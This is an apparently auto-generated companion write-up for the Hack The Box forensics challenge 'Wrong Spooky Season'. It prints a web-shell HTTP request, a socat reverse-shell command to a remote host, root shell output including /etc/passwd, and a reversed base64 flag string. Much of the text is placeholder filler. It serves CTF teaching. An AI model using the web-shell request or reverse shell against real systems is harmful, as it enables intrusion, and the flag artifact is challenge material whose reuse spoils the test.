# Wrong Spooky Season

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BCDE27808A9347DC`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Challenges/Forensics/Wrong Spooky Season/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Challenges/Forensics/Wrong%20Spooky%20Season/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

Public ctf 11 write-up for Wrong Spooky Season.

## Concept

Public ctf 11 write-up for Wrong Spooky Season.

## Objective

Reproduce the documented solution for Wrong Spooky Season and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

socat, python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
GET /e4d1c32a56ca15b3.jsp?cmd=socat%20TCP:{target_ip}:1337%20EXEC:bash HTTP/1.1
Host: {target_ip}:8080
User-Agent: python-requests/2.28.1
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
socat TCP:{target_ip}:1337 EXEC:bash
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** id
uid=0(root) gid=0(root) groups=0(root)
groups
root
uname -r
5.18.0-kali7-amd64
cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
messagebus:x:101:102::/nonexistent:/usr/sbin/nologin
find / -perm -u=s -type f 2>/dev/null
/bin/su
/bin/umount
/bin/mount
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/opens

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
==gC9FSI5tGMwA3cfRjd0o2Xz0GNjNjYfR3c1p2Xn5WMyBXNfRjd0o2eCRFS

Reverse

SFRCe2o0djRfNXByMW5nX2p1c3RfYjNjNG0zX2o0djRfc3AwMGt5ISF9Cg==

Base64 Decode

<REDACTED_FLAG>

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Challenges/Forensics/Wrong Spooky Season/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Challenges/Forensics/Wrong%20Spooky%20Season/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
